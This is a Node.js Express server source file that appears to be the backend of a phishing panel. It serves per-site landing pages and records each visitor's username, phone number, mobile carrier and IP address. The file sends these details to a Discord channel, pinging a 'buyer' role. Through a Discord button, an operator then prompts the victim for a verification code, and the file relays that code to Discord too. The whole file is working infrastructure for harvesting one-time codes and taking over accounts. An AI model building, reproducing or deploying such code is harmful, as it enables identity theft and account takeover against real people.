const express = require("express");
const path = require("path");
const nacl = require("tweetnacl");
const fs = require("fs");
require("dotenv").config();

const { client, SESSIONS: sessions } = require("./bot_modo");

const app = express();
const PORT = process.env.PORT || 3000;

const DATA_DIR = process.env.DATA_DIR || ".";
const DB_FILE = path.join(DATA_DIR, "db.json");

function loadDB() {
  try { return JSON.parse(fs.readFileSync(DB_FILE, "utf8")); }
  catch { return { sites: {}, invites: {} }; }
}

function detectOperator(phone) {
  let p = String(phone || "").replace(/[^0-9]/g, "");
  if (p.startsWith("33")) p = "0" + p.slice(2);
  if (p.length === 9) p = "0" + p;
  if (!p.startsWith("0") || p.length !== 10) return "Inconnu";
  if (/^06(19|51)/.test(p)) return "Free";
  if (/^07(0[0-9])/.test(p)) return "Free";
  if (/^06(07|20|3[0-4]|3[7-9]|4[4-5]|47|54|57|60|62|68|72|74|76|79|8[2-3]|8[5-6]|8[8-9]|91|9[3-4]|9[6-9])/.test(p)) return "Orange";
  if (/^07(5[5-8]|61|6[5-7]|69|72|75|77|81|83|8[6-8]|9[0-8])/.test(p)) return "Orange";
  if (/^06(0[1-4]|0[8-9]|1[0-1]|15|2[4-8]|35|37|40|43|46|48|50|56|58|61|63|66|69|7[0-1]|75|78|84|87|92|95)/.test(p)) return "SFR";
  if (/^07(5[0-3]|60|68|76|7[8-9]|82|85|89|99)/.test(p)) return "SFR";
  if (/^06(0[5-6]|1[2-4]|1[6-8]|2[2-3]|29|36|41|49|5[2-3]|55|59|65|67|73|77|8[0-1]|90|95)/.test(p)) return "Bouygues";
  if (/^07(54|59|6[2-4]|7[0-1]|73|74|80|84)/.test(p)) return "Bouygues";
  return "Inconnu";
}

function getClientIP(req) {
  const fwd = req.headers["x-forwarded-for"];
  if (fwd) {
    const first = String(fwd).split(",")[0].trim();
    if (first) return first;
  }
  return (req.headers["cf-connecting-ip"] || req.headers["x-real-ip"] || req.socket?.remoteAddress || "Inconnue").replace(/^::ffff:/, "");
}

function discordRelative(secondsAgo) {
  const now = Math.floor(Date.now() / 1000);
  return `<t:${now - secondsAgo}:R>`;
}

async function discordRequest(method, endpoint, body) {
  const token = process.env.DISCORD_BOT_TOKEN;
  if (!token) return null;
  try {
    const r = await fetch(`https://discord.com/api/v10${endpoint}`, {
      method,
      headers: { Authorization: `Bot ${token}`, "Content-Type": "application/json" },
      body: body ? JSON.stringify(body) : undefined
    });
    if (!r.ok) {
      console.error("Discord API error:", r.status, await r.text());
      return null;
    }
    return await r.json();
  } catch (e) {
    console.error("Discord fetch error", e);
    return null;
  }
}

// ✅ Container V2 dans components_v2 + boutons dans components
function buildMessageBody(session) {
  return {
    content: `<@&${process.env.ROLE_BUYER_ID}> 🔔 Nouveau numéro !`,
    components_v2: [
      {
        type: 17,
        components: [
          { type: 10, content: `## <:noel:1578801733365403801> Numéro <:noel:1578801733365403801>` },
          { type: 14, divider: true, spacing: 1 },
          { type: 10, content: session.message }
        ]
      }
    ],
    components: [
      {
        type: 1,
        components: [
          { type: 2, style: 1, label: "Demander le code", custom_id: `reqcode:${session.id}`, disabled: session.actionLocked === true },
          { type: 2, style: 4, label: "Numéro invalide", custom_id: `invalid:${session.id}`, disabled: session.actionLocked === true }
        ]
      }
    ]
  };
}

async function postSessionMessage(session) {
  const db = loadDB();
  const site = session.siteSlug ? db.sites[session.siteSlug] : null;
  const channel = site && site.channelId ? site.channelId : process.env.DISCORD_CHANNEL_ID;
  if (!channel) return;

  const msg = await discordRequest("POST", `/channels/${channel}/messages`, buildMessageBody(session));
  if (msg && msg.id) {
    session.messageId = msg.id;
    session.channelId = channel;
  }
}

async function editSessionMessage(session) {
  if (!session.messageId || !session.channelId) return;
  await discordRequest("PATCH", `/channels/${session.channelId}/messages/${session.messageId}`, {
    components_v2: [
      {
        type: 17,
        components: [
          { type: 10, content: `## <:noel:1578801733365403801> Numéro <:noel:1578801733365403801>` },
          { type: 14, divider: true, spacing: 1 },
          { type: 10, content: session.message }
        ]
      }
    ],
    components: [
      {
        type: 1,
        components: [
          { type: 2, style: 1, label: "Demander le code", custom_id: `reqcode:${session.id}`, disabled: session.actionLocked === true },
          { type: 2, style: 4, label: "Numéro invalide", custom_id: `invalid:${session.id}`, disabled: session.actionLocked === true }
        ]
      }
    ]
  });
}

function verifyDiscordSignature(req) {
  const signature = req.get("X-Signature-Ed25519");
  const timestamp = req.get("X-Signature-Timestamp");
  const publicKey = process.env.DISCORD_PUBLIC_KEY;
  if (!signature || !timestamp || !req.rawBody || !publicKey) return false;
  try {
    return nacl.sign.detached.verify(
      Buffer.from(timestamp + req.rawBody.toString("utf8")),
      Buffer.from(signature, "hex"),
      Buffer.from(publicKey.trim(), "hex")
    );
  } catch { return false; }
}

app.set("trust proxy", true);
app.use(express.json({ verify: (req, res, buf) => { req.rawBody = buf; } }));

app.get("/u/:slug", (req, res) => {
  const db = loadDB();
  const site = db.sites[req.params.slug];
  if (!site || site.closed === 1) {
    return res.status(404).send(`
      <!doctype html><html lang="fr"><head><meta charset="utf-8"><title>Site supprimé</title>
      <link rel="stylesheet" href="/css/base.css"></head><body>
      <div class="bg"><div class="bg-glow g1"></div><div class="bg-grid"></div></div>
      <div class="main"><div class="card" style="text-align:center;max-width:400px;margin:auto">
      <h2 style="color:#ef4444">Site supprimé</h2>
      <p style="color:#b0b3c3">Ce site n'est plus disponible.</p>
      </div></div></body></html>
    `);
  }
  return res.sendFile(path.join(__dirname, "index.html"));
});

app.use(express.static(__dirname));

app.post("/api/check-username", async (req, res) => {
  const username = String(req.body?.username || "").trim();
  if (username.length < 3) return res.json({ exists: false, error: "Pseudo trop court." });
  return res.json({ exists: true, username, displayName: username, avatar: null });
});

app.post("/api/session", async (req, res) => {
  const body = req.body || {};
  const username = String(body.username || "").trim() || "Inconnu";
  const displayName = String(body.displayName || body.username || "").trim() || "Inconnu";
  const phoneRaw = String(body.phone || "").trim();
  let phoneDigits = phoneRaw.replace(/[^0-9]/g, "");
  if (phoneDigits.startsWith("33")) phoneDigits = "0" + phoneDigits.slice(2);
  if (phoneDigits.length === 9) phoneDigits = "0" + phoneDigits;
  const phoneFormatted = phoneDigits.replace(/(\d{2})(?=\d)/g, "$1 ").trim() || "Non renseigné";
  const operator = detectOperator(phoneDigits);
  const ip = getClientIP(req);
  const whenRel = discordRelative(0);
  const claim = "`Personne`";

  const message = `<:users:1578798368220651640> **Username :** \`${username}\`\n<:phone:1578798419315531916> **Phone :** \`${phoneFormatted}\`\n<:operateur:1578798454526705714> **Opérateur :** \`${operator}\`\n<:Ip:1578798478363205662> **IP :** \`${ip}\`\n<:41158timer:1578798513838624873> **Il y a :** ${whenRel}\n<:Couronne_Blanche:1578798530091425915> **Claim :** ${claim}`;

  const sessionId = Math.random().toString(36).slice(2, 12);
  const siteSlug = String(body.siteSlug || "").trim();

  const session = {
    id: sessionId,
    ip,
    username,
    phone: phoneFormatted,
    operator,
    when: Date.now(),
    status: "waiting",
    codeDigits: 4,
    actionLocked: false,
    message,
    messageId: null,
    channelId: null,
    siteSlug
  };

  sessions.set(sessionId, session);
  await postSessionMessage(session);
  return res.json({ demo: true, success: true, sessionId });
});

app.get("/api/status/:id", (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.json({ status: "waiting" });
  return res.json({ status: s.status, codeDigits: s.codeDigits });
});

app.post("/api/code", async (req, res) => {
  const { sessionId, code } = req.body || {};
  const s = sessions.get(sessionId);
  if (s) {
    s.status = "code_submitted";
    const channel = s.channelId || process.env.DISCORD_CHANNEL_ID;
    if (channel && code) {
      await discordRequest("POST", `/channels/${channel}/messages`, {
        content: `<@&${process.env.ROLE_BUYER_ID}> 🔔 Nouveau code !`,
        components_v2: [
          {
            type: 17,
            components: [
              { type: 10, content: `## <:noel:1578801733365403801> Code <:noel:1578801733365403801>` },
              { type: 14, divider: true, spacing: 1 },
              { type: 10, content: s.message },
              { type: 14, divider: true, spacing: 2 },
              { type: 10, content: `<:valide:1578831495047544862> **Code :** \`${code}\`` }
            ]
          }
        ]
      });
    }
  }
  return res.json({ success: true, demo: true });
});

app.post("/api/reset", (req, res) => {
  const { sessionId } = req.body || {};
  if (sessionId) sessions.delete(sessionId);
  return res.json({ success: true });
});

app.post("/api/discord/interactions", async (req, res) => {
  if (!verifyDiscordSignature(req)) return res.status(401).send("invalid request signature");
  const interaction = req.body || {};
  if (interaction.type === 1) return res.json({ type: 1 });
  if (interaction.type === 3) {
    const customId = interaction.data?.custom_id || "";
    const [action, sessionId] = customId.split(":");
    const session = sessions.get(sessionId);
    if (!session) return res.json({ type: 4, data: { content: "Session introuvable.", flags: 64 } });
    if (session.actionLocked) return res.json({ type: 4, data: { content: "Session verrouillée.", flags: 64 } });
    res.json({ type: 6 });
    setTimeout(async () => {
      if (action === "reqcode") { session.status = "accept"; session.codeDigits = 4; await editSessionMessage(session); }
      else if (action === "invalid") { session.actionLocked = true; session.status = "reject"; await editSessionMessage(session); }
    }, 100);
    return;
  }
  return res.json({ type: 4, data: { content: "Action non reconnue.", flags: 64 } });
});

app.listen(PORT, "0.0.0.0", () => {
  console.log(`Serveur lancé sur le port ${PORT}`);
});
